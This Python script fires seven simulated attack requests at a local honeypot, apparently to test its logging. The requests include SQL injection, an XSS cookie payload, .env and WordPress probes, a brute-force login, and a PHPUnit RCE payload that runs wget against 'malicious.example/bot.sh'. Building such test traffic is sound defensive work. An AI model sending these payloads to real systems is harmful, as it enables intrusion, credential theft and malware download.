import time
import requests

TARGET = "http://127.0.0.1:8080"

SIMULATED_ATTACKS = [
    {
        "name": "Reconnaissance Scan",
        "method": "GET",
        "path": "/robots.txt",
        "headers": {"User-Agent": "Mozilla/5.0 (compatible; Nmap Scripting Engine)", "X-Forwarded-For": "185.220.101.42"},
    },
    {
        "name": "Sensitive .env File Probe",
        "method": "GET",
        "path": "/.env",
        "headers": {"User-Agent": "python-requests/2.31.0", "X-Forwarded-For": "45.155.205.99"},
    },
    {
        "name": "WordPress Admin Probe",
        "method": "GET",
        "path": "/wp-admin/setup-config.php",
        "headers": {"User-Agent": "WPScan v3.8.25", "X-Forwarded-For": "91.240.118.172"},
    },
    {
        "name": "WordPress Brute Force Login",
        "method": "POST",
        "path": "/wp-login.php",
        "data": {"log": "admin", "pwd": "Password123!"},
        "headers": {"User-Agent": "Mozilla/5.0", "X-Forwarded-For": "194.26.135.84"},
    },
    {
        "name": "SQL Injection Probe",
        "method": "GET",
        "path": "/index.php?id=1' UNION SELECT username,password FROM wp_users--",
        "headers": {"User-Agent": "sqlmap/1.7.11", "X-Forwarded-For": "103.145.13.55"},
    },
    {
        "name": "Cross-Site Scripting (XSS)",
        "method": "GET",
        "path": "/search?q=%3Cscript%3Ealert(document.cookie)%3C/script%3E",
        "headers": {"User-Agent": "Nikto/2.5.0", "X-Forwarded-For": "178.128.83.165"},
    },
    {
        "name": "Remote Code Execution Probe",
        "method": "POST",
        "path": "/vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php",
        "data": "<?php system('wget http://malicious.example/bot.sh'); ?>",
        "headers": {"User-Agent": "Nuclei - Open-source project", "X-Forwarded-For": "162.142.125.10"},
    },
]


def run_simulation():
    print(f"[*] Firing {len(SIMULATED_ATTACKS)} simulated attacks at {TARGET}...\n")
    for attack in SIMULATED_ATTACKS:
        url = f"{TARGET}{attack['path']}"
        try:
            resp = requests.request(
                method=attack["method"],
                url=url,
                data=attack.get("data"),
                headers=attack["headers"],
                timeout=5,
            )
            print(f"[+] Sent: {attack['name']:<30} -> HTTP {resp.status_code}")
        except requests.RequestException as exc:
            print(f"[!] Failed to connect to honeypot: {exc}")
            return
        time.sleep(0.3)
    print("\n[*] Simulation complete! All events logged to data/sme_guard.db.")


if __name__ == "__main__":
    run_simulation()